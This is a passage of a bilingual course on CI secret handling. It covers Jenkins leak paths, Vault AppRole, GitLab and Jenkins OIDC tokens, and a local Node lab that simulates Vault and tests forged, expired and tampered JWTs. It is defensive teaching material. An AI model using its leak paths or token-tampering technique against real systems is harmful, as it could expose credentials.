<p><strong>Đạt khi:</strong> sau bước 2 chương trình ghi <code>số dòng phải sửa: 0</code>; sau bước 3 cả hai script đều ghi <code>mật khẩu nằm trong log: KHÔNG</code>; sau bước 4 dòng <code>POST</code> của <code>intern-moi</code> có chữ <code>KHÔNG có trong danh sách admin</code>; runbook có bước gỡ khoá công khai khỏi <code>authorized_keys</code>.</p></div>
<p>🛠 Phần mốc dự án 4 (pipeline LabFlow không để bí mật lọt log) được làm trọn ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-5-lab">lab chương 4</a>.</p>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">String interpolation (nội suy chuỗi)</span><span class="v">Dán giá trị biến vào giữa chuỗi trước khi chuỗi được dùng.</span></div>
<div class="kv"><span class="k">Command injection (chèn lệnh)</span><span class="v">Dữ liệu người khác đưa vào bị shell hiểu thành lệnh.</span></div>
<div class="kv"><span class="k">xtrace, set -x (in vết)</span><span class="v">Shell in từng lệnh đã thay biến trước khi chạy.</span></div>
<div class="kv"><span class="k">Script Console (ô chạy mã quản trị)</span><span class="v">Chạy Groovy tuỳ ý trong Jenkins, cần quyền Administer.</span></div>
<div class="kv"><span class="k">Replay (chạy lại có sửa)</span><span class="v">Chạy lại một build Pipeline với script đã sửa, không cần commit.</span></div>
<div class="kv"><span class="k">Revoke (thu hồi)</span><span class="v">Làm bí mật cũ hết tác dụng ở nơi đã cấp nó.</span></div>
<div class="kv"><span class="k">Rotate (xoay vòng bí mật)</span><span class="v">Cấp giá trị mới, chuyển người dùng sang, thu hồi giá trị cũ.</span></div>
<div class="kv"><span class="k">Audit log (nhật ký kiểm toán)</span><span class="v">Ghi ai đã làm gì, lúc nào.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Lệnh có bí mật hoặc dữ liệu từ người ngoài: chuỗi Groovy <strong>nháy đơn</strong>, để shell đọc biến; với chương trình ngoài, đưa bí mật qua stdin hoặc tệp cấu hình chứ không qua đối số.</li>
<li>Che <code>****</code> chỉ tác động lên log; nó không cứu bảng tiến trình, tệp hay request mạng.</li>
<li>Step <code>sh</code> bật <code>-xe</code> sẵn; đặt <code>set +x</code> trước khi nạp hay xử lý bí mật.</li>
<li>Ai sửa được pipeline của job thì đọc được credential job đó với tới; ai có Administer thì đọc được mọi bí mật qua Script Console.</li>
<li>Đã lộ thì thu hồi ở nơi cấp; xoá log không làm bí mật cũ chết.</li>
<li>Nghi controller bị xâm nhập thì coi mọi bí mật trên đó đã lộ.</li>
</ul>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/jenkinsfile/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using a Jenkinsfile</span><span class="lc-sub">Nội suy chuỗi, vì sao không dùng với credential, và chèn lệnh qua nội suy.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/workflow-durable-task-step/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">Pipeline step reference — sh</span><span class="lc-sub">Cờ mặc định của shell, returnStdout và returnStatus.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/managing/script-console/" target="_blank" rel="noopener">
  <span class="lc-ico">🗝️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Script Console</span><span class="lc-sub">Ai dùng được, với tới đâu, và cách gọi từ xa.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/blog/2019/02/21/credentials-masking/" target="_blank" rel="noopener">
  <span class="lc-ico">🙈</span>
  <span class="lc-body"><span class="lc-title">Limitations of Credentials Masking</span><span class="lc-sub">Bài blog chính thức: che log không chặn được gì.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/credentials-binding/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">Credentials Binding plugin</span><span class="lc-sub">Lời khuyên về nháy, set +x và các cảnh báo bảo mật đã có.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/access-control/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Access control</span><span class="lc-sub">Quyền Overall/Administer và các lỗi phân quyền hay gặp.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/audit-trail/" target="_blank" rel="noopener">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">Audit Trail plugin</span><span class="lc-sub">Ghi dấu vết thao tác, gồm việc dùng script Groovy.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Security Advisory 2024-01-24</span><span class="lc-sub">CVE-2024-23897: đọc tệp tuỳ ý qua CLI.</span></span>
</a>
<a class="link-card" href="https://github.com/gitleaks/gitleaks" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">gitleaks</span><span class="lc-sub">Công cụ dò bí mật dùng trong demo log.</span></span>
</a>
</div>
`,
    },
    {
      title: "4.4 — External secret stores: Vault and cloud secret managers|||4.4 — Kho bí mật bên ngoài: Vault và trình quản lý bí mật của cloud",
      slug: "jgc-4-4-ben-ngoai",
      type: "LESSON",
      isFreePreview: true,
      description: "Lấy bí mật lúc chạy từ Vault hoặc cloud, cho Jenkins và GitLab đổi ID token lấy quyền ngắn hạn, và biết khi nào chưa đáng làm.",
      content: `${SL('jgc-04-4')}
<div class="ml-en">
<span class="eyebrow">Chapter 4 · Lesson 4.4 · External secret stores</span>
<h2>A good secret does not wait inside Jenkins: the pipeline proves who it is and receives only what it needs, for a few minutes</h2>
<p class="lead">This lesson answers: how a pipeline fetches secrets <em>at run time</em> from a separate store (HashiCorp Vault, a cloud secret manager), how Jenkins and GitLab use OIDC so you stop keeping long-lived keys, and when all of this is <em>not</em> worth it. Afterwards you can read a pipeline that uses <code>withVault</code> or <code>id_tokens</code>, find out why it is rejected, and run a full "trade a token for a secret" loop on your own machine.</p>

<p>First week of an internship: the deploy pipeline is red with one line, <code>permission denied</code>. You open Jenkins to look for the database password and no credential contains it. The password is not in Jenkins. It lives in another system, and the pipeline has to "ask to get in" on every run. To fix it you must know who asks, with what, and at which door it is stopped.</p>

<h3>Picking up from the last lessons</h3>
<p><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">Lesson 4.2</a> stored secrets in the credentials store on the controller (the Jenkins coordinating machine). <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">Lesson 4.3</a> showed that a correctly stored secret still leaks through double quotes, <code>set -x</code> and the Script Console. One root problem remains: a <em>long-lived</em> copy of every secret still sits in one place.</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-3-oidc">GitHub Actions 6.3 — OIDC</a>: with OIDC (OpenID Connect, a standard for one system to prove its identity to another) a job asks for a signed token describing itself and trades it for short-lived access. The claims (fields inside the token) <code>aud</code> and <code>sub</code> are where the receiver decides whether to trust it. And <a href="/courses/cloud-aws/learn?lessonSlug=aws-6-3-bi-mat">Cloud AWS 6.3</a> introduced Secrets Manager and Parameter Store. This lesson repeats neither.</p></div>
<p>What is new here: how Jenkins and GitLab issue tokens differently from GitHub, how Vault accepts them, and the whole road from pipeline to secret.</p>

<h3>Stored in advance or requested at run time</h3>
<p>An <strong>external secret store</strong> (a service dedicated to keeping secrets, separate from the CI tool) holds the original value, checks who may read it, and records who did. Picture it this way: the Jenkins store is a taxi dispatcher keeping every customer's gate key in a drawer. An external store is a building with a reception desk: the driver shows a staff card, reception checks it and lends <em>one</em> key, which stops working when the time is up.</p>
<table>
<thead><tr><th></th><th>Kept in Jenkins / GitLab variables</th><th>Requested at run time from an external store</th></tr></thead>
<tbody>
<tr><td>Where the original lives</td><td>Inside the CI tool</td><td>Inside the secret store</td></tr>
<tr><td>Changing a password (rotation)</td><td>Edit every place that holds it</td><td>Edit one place; the next build picks it up</td></tr>
<tr><td>Knowing who read it</td><td>Hard to answer fully</td><td>The store has an access log (it must be enabled and kept)</td></tr>
<tr><td>One more thing to operate</td><td>No</td><td>Yes: the store must stay up, be backed up, be upgraded</td></tr>
<tr><td>Does the value reach the build machine?</td><td>Yes</td><td><strong>Still yes</strong>, while that step runs</td></tr>
</tbody>
</table>
<p>The last row matters most. An external store does not make a secret invisible: the deploy command still holds the real value, and every leak path from lesson 4.3 is still there. What changes is <em>where the secret is kept</em> and <em>how long it lives</em>.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">The job starts</span><span class="lz-d">Jenkins or GitLab runs the step that needs a secret.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Prove identity</span><span class="lz-d">The job presents evidence: a signed token, or an AppRole pair.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">The store checks</span><span class="lz-d">Right caller, right branch, not expired: it issues a temporary token with a policy (the list of what may be read).</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Read exactly that secret</span><span class="lz-d">Only the paths the policy allows.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Use and discard</span><span class="lz-d">The command ends; the temporary token is revoked or expires on its own.</span></div>
</div>

<h3>Secret zero: what do you use to get into the store?</h3>
<p>To read the store, the job must prove who it is. If that proof is a password kept in Jenkins, you have only turned ten secrets into one secret that opens all ten. This is called <strong>secret zero</strong> (the first secret used to obtain all the others). There are three answers:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">A stored pair</span><span class="lz-v">Vault's AppRole: a <code>role_id</code> and a <code>secret_id</code>. You still keep something in CI; in exchange you can limit its lifetime and number of uses.</span></div>
<div class="lz-layer"><span class="lz-k">The identity of the machine</span><span class="lz-v">The build machine is a cloud VM or pod with a role attached. Nothing is stored, but <em>every</em> job on that machine gets those permissions.</span></div>
<div class="lz-layer"><span class="lz-k">The identity of the job</span><span class="lz-v">OIDC: the CI tool signs a token for this very job. Nothing is stored, and the store can tell project, branch and job apart.</span></div>
</div>
<p>The third is the narrowest. But it requires the store to <em>verify the signature</em> of Jenkins or GitLab, which means obtaining the issuer's public key. We will see this is where internal Jenkins servers often get stuck.</p>

<h3>Road 1: Jenkins + the HashiCorp Vault plugin with AppRole</h3>
<p><strong>HashiCorp Vault</strong> is a secret store you can host yourself. The Jenkins HashiCorp Vault plugin adds the <code>withVault</code> step: it logs in to Vault with a credential of kind Vault App Role, reads the values you list, and puts them in environment variables that exist only inside the block.</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Deploy staging') {
      steps {
        withVault([
          configuration: [vaultUrl: 'https://vault.labflow.test:8200',
                          vaultCredentialId: 'labflow-approle',
                          engineVersion: 2],
          vaultSecrets: [[path: 'secret/labflow/staging', engineVersion: 2,
            secretValues: [[envVar: 'DATABASE_URL', vaultKey: 'DATABASE_URL']]]]
        ]) {
          sh './ci/deploy.sh'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins, Groovy or Vault) — on your machine you should see:</strong> a green stage, <code>deploy.sh</code> receiving <code>DATABASE_URL</code>, and if the value is printed by mistake the log generally shows <code>****</code>. <strong>Done when:</strong> you change the value in Vault, rebuild without editing anything in Jenkins, and the deploy step receives the new value.</p></div>
<p>Read three things: <code>vaultUrl</code> is the store address; <code>vaultCredentialId</code> is the ID of a Jenkins credential (this is your secret zero); <code>secretValues</code> maps a Vault key (<code>vaultKey</code>) to a variable name (<code>envVar</code>). Configuration can be set globally, per folder or per job; job beats folder, folder beats global. The plugin page says secrets are "generally" masked in the log. That word is why lesson 4.3 still applies.</p>
<p>On the Vault side an administrator creates the AppRole as below. The block also shows two things you will hear at work: <strong>dynamic secrets</strong> (the store creates a new account for each request) and the AWS Secrets Manager read command.</p>
<pre><code class="language-bash"># AppRole: a "role ID + secret ID" pair for machines
vault auth enable approle
vault write auth/approle/role/labflow-ci token_policies=labflow-staging secret_id_ttl=720h token_ttl=20m token_max_ttl=30m
vault read auth/approle/role/labflow-ci/role-id
vault write -f auth/approle/role/labflow-ci/secret-id

# dynamic secrets: every read creates a new database account with an expiry
# (the database secrets engine must be configured first)
vault read database/creds/my-role

# AWS Secrets Manager: read one secret (needs secretsmanager:GetSecretValue)
aws secretsmanager get-secret-value --secret-id labflow/staging/db --query SecretString --output text</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Vault and uses no AWS account) — on your machine you should see:</strong> reading <code>role-id</code> returns one identifier; creating a <code>secret-id</code> returns another. Reading <code>database/creds/my-role</code> returns a username and password with a <code>lease_id</code> and <code>lease_duration</code>. <strong>Done when:</strong> two reads give two different accounts. The AWS command needs your own account and an existing secret.</p></div>
<p>A <strong>lease</strong> (a rental with an expiry) is how Vault manages dynamic secrets: when it ends the account is revoked unless renewed. The key–value (KV) engine issues no lease: a static value read out is still a static value.</p>
<div class="callout warn"><p><strong>The <code>secret_id</code> stored in Jenkins expires too.</strong> <code>withVault</code> logs in every time with the same <code>secret_id</code> saved in the credential <code>labflow-approle</code>. <code>secret_id_ttl=720h</code> means about 30 days; after that every build fails to log in. So you need a reissue routine with a named owner and a reminder <em>before</em> the deadline: run <code>vault write -f auth/approle/role/labflow-ci/secret-id</code>, put the new value into the credential <code>labflow-approle</code>, then run a build to check. Do not cap the number of uses (<code>secret_id_num_uses</code>) of a statically stored value either: it runs out the same way.</p><p>A very short TTL such as <code>10m</code> only works when a trusted party issues a fresh <code>secret_id</code> for <em>each run</em> and hands it to that job. A credential stored once in Jenkins cannot do that.</p></div>

<h3>Road 2: GitLab and Jenkins sign a token for the job (OIDC)</h3>
<p>In GitLab you declare <code>id_tokens</code> in the job. GitLab puts a JWT (JSON Web Token: a three-part string of header, payload and signature), signed with RS256, into that variable. The keyword is available on the Free tier too.</p>
<pre><code class="language-yaml">stages:
  - deploy

deploy-staging:
  stage: deploy
  tags: [labflow]              # runner that already has bash, curl, jq
  id_tokens:
    VAULT_ID_TOKEN:
      aud: https://vault.labflow.test
  variables:
    VAULT_ADDR: https://vault.labflow.test:8200
    VAULT_ROLE: labflow-staging
    SECRET_PATH: secret/data/labflow/staging
  script:
    - ./ci/lay-bi-mat.sh ./ci/deploy.sh
  rules:
    - if: '$CI_COMMIT_BRANCH == "main"'</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitLab Runner) — in your GitLab.com project you should see:</strong> the job receiving <code>VAULT_ID_TOKEN</code>. The address <code>vault.labflow.test</code> is an example: replace it with a Vault your runner can reach and which can obtain GitLab's public key. <strong>Done when:</strong> (after Vault has been told to trust GitLab, below) the job on a protected <code>main</code> reads the secret, and on other branches the job <em>does not appear</em>. To watch Vault itself refuse: on an unprotected test branch, temporarily remove <code>rules</code> (keeping the real <code>VAULT_ADDR</code>), change the script to <code>./ci/lay-bi-mat.sh true</code> so nothing gets deployed, run it, see the login rejected, then restore the file. If the job stays pending, check whether that runner only accepts protected branches.</p></div>
<div class="callout danger"><p><strong><code>rules</code> is not a security layer.</strong> It only decides whether GitLab creates the job, and whoever pushes a branch can edit it in that branch's <code>.gitlab-ci.yml</code>. The layer that actually blocks is <code>bound_claims</code> in the Vault role: it lives in the store, out of reach of the person pushing code.</p></div>
<h4>Making Vault trust the real GitLab</h4>
<p>Before it can accept the job's token, Vault must know where to get the public key and which issuer to accept. <code>oidc_discovery_url</code> is the address from which Vault fetches the keys itself; <code>bound_issuer</code> must equal the token's <code>iss</code> claim. The policy and role files are shown in the section "The role on the store side".</p>
<pre><code class="language-bash"># run on a REAL Vault that your runner can reach (not the -dev one on your laptop)
vault auth enable jwt
vault write auth/jwt/config oidc_discovery_url="https://gitlab.com" bound_issuer="https://gitlab.com"
vault policy write labflow-staging chinh-sach.hcl
# first replace "project_id": "42" in vai-tro.json with your project's ID
vault write auth/jwt/role/labflow-staging @vai-tro.json
# skip the next line if secret/ already has KV v2 enabled
# if this path already holds a real secret, do NOT run kv put: the fake value would overwrite it
vault secrets enable -path=secret kv-v2
vault kv put secret/labflow/staging DATABASE_URL=gia-tri-gia-de-thu</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Vault and no GitLab Runner).</strong> Three things to match: (1) <code>project_id</code> <code>42</code> is an example, use your project's real ID; (2) <code>aud:</code> in <code>.gitlab-ci.yml</code> must match <code>bound_audiences</code> in the role, here both are <code>https://vault.labflow.test</code>; (3) with self-managed GitLab, replace <code>https://gitlab.com</code> in both places with your instance's address. GitLab's Vault page writes <code>bound_issuer</code> without <code>https://</code> in its example, while the sample ID token has it; if you get an issuer error, decode the <code>iss</code> of a real token and copy it exactly.</p></div>
<p>Fields worth remembering in a GitLab token, per the ID token documentation:</p>
<table>
<thead><tr><th>Claim</th><th>What it says</th><th>Example</th></tr></thead>
<tbody>
<tr><td><code>iss</code></td><td>Who issued it</td><td>Your GitLab address</td></tr>
<tr><td><code>aud</code></td><td>Who the token is for</td><td>The value you put under <code>aud:</code></td></tr>
<tr><td><code>sub</code></td><td>Who this job is (default format)</td><td><code>project_path:nhom/labflow:ref_type:branch:ref:main</code></td></tr>
<tr><td><code>project_id</code></td><td>Numeric project ID</td><td><code>42</code></td></tr>
<tr><td><code>ref</code>, <code>ref_type</code></td><td>Which branch or tag</td><td><code>main</code>, <code>branch</code></td></tr>
<tr><td><code>ref_protected</code></td><td>Whether the branch/tag is protected</td><td><code>true</code></td></tr>
<tr><td><code>exp</code></td><td>When it expires</td><td>The job timeout if one is set; otherwise 5 minutes</td></tr>
</tbody>
</table>
<p><strong>Jenkins</strong> core does not issue such tokens; you install the <strong>OpenID Connect Provider</strong> plugin. It adds two credential kinds: "OpenID Connect id token" (a string) and "OpenID Connect id token as file". You bind them with the same <code>withCredentials</code> from lesson 4.2, and each binding produces a fresh token for that build:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    VAULT_ADDR  = 'https://vault.labflow.test:8200'
    VAULT_ROLE  = 'labflow-staging-jenkins'
    SECRET_PATH = 'secret/data/labflow/staging'
    VAULT_AUTH_PATH = 'jwt-jenkins'
  }
  stages {
    stage('Deploy staging') {
      when { branch 'main' }
      steps {
        withCredentials([string(credentialsId: 'labflow-oidc-vault', variable: 'VAULT_ID_TOKEN')]) {
          sh './ci/lay-bi-mat.sh ./ci/deploy.sh'
        }
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins) — on your machine you should see:</strong> a credential <code>labflow-oidc-vault</code> of an id token kind, with an <code>aud</code> matching the Vault role; the build receives a three-part dot-separated string (do not print it). <strong>Done when:</strong> (with the <code>jwt-jenkins</code> mount below configured) <code>lay-bi-mat.sh</code> logs in while Jenkins holds no Vault password at all.</p></div>
<p><code>when { branch 'main' }</code> needs a <strong>Multibranch Pipeline</strong> job; an ordinary Pipeline job will skip this stage.</p>
<p>The biggest difference from GitHub and GitLab: the default Jenkins <code>sub</code> is the <strong>URL of the job</strong> (claims are configurable). So Jenkins needs its own role on the store side, for example <code>labflow-staging-jenkins</code>; do not reuse the GitLab role. The safe way to write it: decode a real token from the job, read <code>sub</code>, and copy that exact string.</p>
<p>A role alone is <strong>not enough</strong>. The configuration of one auth mount (a place where a login method is switched on, at its own path) holds one key source and one <code>bound_issuer</code>. Jenkins has a different issuer and different keys from GitLab, so it usually needs <em>its own mount</em>:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">auth/jwt</span><span class="lz-v">Trusts GitLab’s issuer and keys. Role <code>labflow-staging</code>. Login at <code>/v1/auth/jwt/login</code>.</span></div>
<div class="lz-layer"><span class="lz-k">auth/jwt-jenkins</span><span class="lz-v">Trusts Jenkins’ issuer and keys. Role <code>labflow-staging-jenkins</code>. Login at <code>/v1/auth/jwt-jenkins/login</code>.</span></div>
</div>
<p>That is why the Jenkinsfile above sets <code>VAULT_AUTH_PATH = 'jwt-jenkins'</code>; the secret script reads this variable and falls back to <code>jwt</code>. The Jenkins role, saved as <code>vai-tro-jenkins.json</code>, binds <code>sub</code> instead of GitLab's claims:</p>
<pre><code class="language-json">{
  "role_type": "jwt",
  "user_claim": "sub",
  "bound_audiences": ["https://vault.labflow.test"],
  "bound_claims": {
    "sub": "https://jenkins.labflow.test/job/labflow/job/main/"
  },
  "token_policies": ["labflow-staging"],
  "token_ttl": "10m",
  "token_explicit_max_ttl": "15m"
}</code></pre>
<pre><code class="language-bash"># a separate mount for Jenkins, next to GitLab's jwt mount
vault auth enable -path=jwt-jenkins jwt
# use the issuer URI that Jenkins shows; Vault must be able to reach it
vault write auth/jwt-jenkins/config oidc_discovery_url="https://jenkins.labflow.test/oidc" bound_issuer="https://jenkins.labflow.test/oidc"
vault write auth/jwt-jenkins/role/labflow-staging-jenkins @vai-tro-jenkins.json</code></pre>
<div class="callout warn"><p><strong>Commands not run in this lesson (the authoring machine has no Jenkins or Vault).</strong> <code>jenkins.labflow.test</code> and the job path are examples. By default the issuer is typically <code>https://YOUR_JENKINS_HOST/oidc</code>; copy the issuer URI that the credential shows. The credential's audience must be <code>https://vault.labflow.test</code> to match <code>bound_audiences</code>. The policy <code>labflow-staging</code> must already be loaded.</p></div>

<h3>The role on the store side: where the real decision lives</h3>
<p>A signed token only says "I am job X". Whether to let it in is decided by the <strong>role</strong> configured in the store. These are <code>vai-tro.json</code> (the role) and <code>chinh-sach.hcl</code> (the policy, written in HCL, HashiCorp's configuration language):</p>
<pre><code class="language-json">{
  "role_type": "jwt",
  "user_claim": "sub",
  "bound_audiences": ["https://vault.labflow.test"],
  "bound_claims": {
    "project_id": "42",
    "ref_protected": "true",
    "ref_type": "branch",
    "ref": "main"
  },
  "token_policies": ["labflow-staging"],
  "token_ttl": "10m",
  "token_explicit_max_ttl": "15m"
}</code></pre>
<pre><code class="language-text">path "secret/data/labflow/staging" {
  capabilities = ["read"]
}</code></pre>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Signature valid?</div><div class="lz-nsub">Checked with the issuer's public key. Change one character and it fails.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Not expired, right iss?</div><div class="lz-nsub"><code>exp</code> has not passed and the issuer is the configured one.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Right aud?</div><div class="lz-nsub"><code>bound_audiences</code> blocks tokens requested for another service. If the token has <code>aud</code>, the role must match it.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Right claims?</div><div class="lz-nsub"><code>bound_claims</code>: right project, right branch, branch protected.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">May read what?</div><div class="lz-nsub"><code>token_policies</code> points to the policy: here, read one staging path only.</div></div></div>
</div>
<p>A detail that costs beginners an afternoon: with KV version 2 the path in the policy and the API contains <code>data/</code> (<code>secret/data/labflow/staging</code>), while with <code>vault kv put</code> you type <code>secret/labflow/staging</code>.</p>

<h3>Step by step: who gets in, who is stopped</h3>
<p>The authoring machine has no Vault. We simulate it in Node; the RSA signatures are real. You need the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (Node 22 or newer, <code>bash</code>, <code>curl</code>, <code>jq</code>, <code>openssl</code>; use WSL on Windows). Create <code>jgc-lab/b44</code>, save <code>vai-tro.json</code> and <code>chinh-sach.hcl</code> from above, then <code>ky-token.mjs</code> (plays GitLab signing tokens):</p>
<pre><code class="language-javascript">// Plays the "issuer": signs an ID token (JWT) with an RSA private key.
import crypto from 'node:crypto';

export const ISSUER = 'http://127.0.0.1:20420';
export const taoKhoa = () =&gt; crypto.generateKeyPairSync('rsa', { modulusLength: 2048 });
const b64 = (o) =&gt; Buffer.from(JSON.stringify(o)).toString('base64url');

// Claim names and the sub format follow GitLab's ID token authentication page
export function claim({ nhanh = 'main', baoVe = true, projectId = '42', duongDan = 'nhom/labflow',
  aud = 'https://vault.labflow.test', gio = Math.floor(Date.now() / 1000), song = 300 } = {}) {
  return {
    iss: ISSUER, aud, iat: gio, nbf: gio, exp: gio + song,
    sub: &#96;project_path:&#36;{duongDan}:ref_type:branch:ref:&#36;{nhanh}&#96;,
    project_id: projectId, ref: nhanh, ref_type: 'branch', ref_protected: String(baoVe),
  };
}

export function ky(noiDung, khoaRieng) {
  const dau = &#96;&#36;{b64({ alg: 'RS256', typ: 'JWT' })}.&#36;{b64(noiDung)}&#96;;
  return &#96;&#36;{dau}.&#36;{crypto.sign('RSA-SHA256', Buffer.from(dau), khoaRieng).toString('base64url')}&#96;;
}</code></pre>
<p><code>vault-gia.mjs</code> plays the store and checks the five doors in the order of the diagram (output and rejection messages are in Vietnamese):</p>
<pre><code class="language-javascript">// SIMULATION of a small part of the Vault API. Reads the real vai-tro.json and chinh-sach.hcl.
import fs from 'node:fs';
import http from 'node:http';
import crypto from 'node:crypto';
import { ISSUER } from './ky-token.mjs';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const vaiTro = JSON.parse(doc('vai-tro.json'));
const duongDuocDoc = [...doc('chinh-sach.hcl').matchAll(/path "([^"]+)"/g)].map((m) =&gt; m[1]);

export function moVaultGia(khoaCongKhai, dongHo = () =&gt; Date.now()) {
  const kho = { 'secret/data/labflow/staging': { DATABASE_URL: 'gia-' + 'a'.repeat(20) },
    'secret/data/labflow/production': { DATABASE_URL: 'gia-' + 'b'.repeat(20) } };
  const phien = new Map(); // Vault token -&gt; expiry time (ms)

  // returns the rejection reason, or null when the ID token meets every condition
  function soat(jwt) {
    const [h, p, s] = jwt.split('.');
    if (!crypto.verify('RSA-SHA256', Buffer.from(&#96;&#36;{h}.&#36;{p}&#96;), khoaCongKhai, Buffer.from(s, 'base64url')))
      return 'chữ ký không khớp';
    const c = JSON.parse(Buffer.from(p, 'base64url'));
    if (c.iss !== ISSUER) return 'iss không khớp';
    if (c.exp * 1000 &lt;= dongHo()) return 'ID token đã hết hạn (exp)';
    if (!vaiTro.bound_audiences.includes(c.aud)) return 'aud không khớp';
    for (const [ten, muon] of Object.entries(vaiTro.bound_claims))
      if (c[ten] !== muon) return &#96;claim &#36;{ten} không khớp&#96;;
    return null;
  }

  const may = http.createServer(async (req, res) =&gt; {
    let than = '';
    for await (const m of req) than += m;
    const tra = (ma, o) =&gt; { res.writeHead(ma, { 'content-type': 'application/json' }); res.end(o ? JSON.stringify(o) : ''); };
    if (req.method === 'POST' &amp;&amp; req.url === '/v1/auth/jwt/login') {
      const lyDo = soat(JSON.parse(than).jwt);
      if (lyDo) return tra(400, { errors: [lyDo] });
      const token = 'phien-' + crypto.randomBytes(8).toString('hex');
      const giay = parseInt(vaiTro.token_ttl, 10) * 60; // vai-tro.json uses minutes
      phien.set(token, dongHo() + giay * 1000);
      return tra(200, { auth: { client_token: token, lease_duration: giay } });
    }
    const token = req.headers['x-vault-token'];
    if (!(phien.get(token) &gt; dongHo())) return tra(403, { errors: ['permission denied'] });
    if (req.url === '/v1/auth/token/revoke-self') { phien.delete(token); return tra(204); }
    const duong = req.url.slice('/v1/'.length);
    if (!duongDuocDoc.includes(duong)) return tra(403, { errors: ['permission denied'] });
    return tra(200, { data: { data: kho[duong] } });
  });
  return { may, kho };
}</code></pre>
<p><code>01-doi-token.mjs</code> sends six different tokens to knock:</p>
<pre><code class="language-javascript">// Who can trade an ID token for a Vault token? RSA signatures are real, Vault is simulated.
import { taoKhoa, claim, ky, ISSUER } from './ky-token.mjs';
import { moVaultGia } from './vault-gia.mjs';

let lech = 0; // fake clock, so we do not wait 11 minutes
const { publicKey, privateKey } = taoKhoa();
const { may } = moVaultGia(publicKey, () =&gt; Date.now() + lech);
await new Promise((ok) =&gt; may.listen(20420, '127.0.0.1', ok));

const dangNhap = async (jwt) =&gt; {
  const r = await fetch(&#96;&#36;{ISSUER}/v1/auth/jwt/login&#96;, { method: 'POST',
    body: JSON.stringify({ role: 'labflow-staging', jwt }) });
  return { ma: r.status, than: await r.json() };
};
const suaTrom = (jwt) =&gt; { // change ref in the payload without re-signing
  const [h, p, s] = jwt.split('.');
  const c = { ...JSON.parse(Buffer.from(p, 'base64url')), ref: 'main', ref_protected: 'true' };
  return &#96;&#36;{h}.&#36;{Buffer.from(JSON.stringify(c)).toString('base64url')}.&#36;{s}&#96;;
};

try {
  console.log('MÔ PHỎNG (không phải Vault thật) — quy tắc theo trang JWT/OIDC auth method của Vault');
  const ca = [
    ['nhánh main được bảo vệ', ky(claim(), privateKey)],
    ['nhánh feature/thu-nghiem', ky(claim({ nhanh: 'feature/thu-nghiem', baoVe: false }), privateKey)],
    ['project khác (id 99)', ky(claim({ projectId: '99', duongDan: 'ke-la/labflow' }), privateKey)],
    ['token xin cho dịch vụ khác', ky(claim({ aud: 'https://gitlab.com' }), privateKey)],
    ['token cũ 10 phút', ky(claim({ gio: Math.floor(Date.now() / 1000) - 600 }), privateKey)],
    ['sửa payload thành main', suaTrom(ky(claim({ nhanh: 'x', baoVe: false }), privateKey))],
  ];
  let phien;
  for (const [ten, jwt] of ca) {
    const { ma, than } = await dangNhap(jwt);
    if (ma === 200) phien = than.auth;
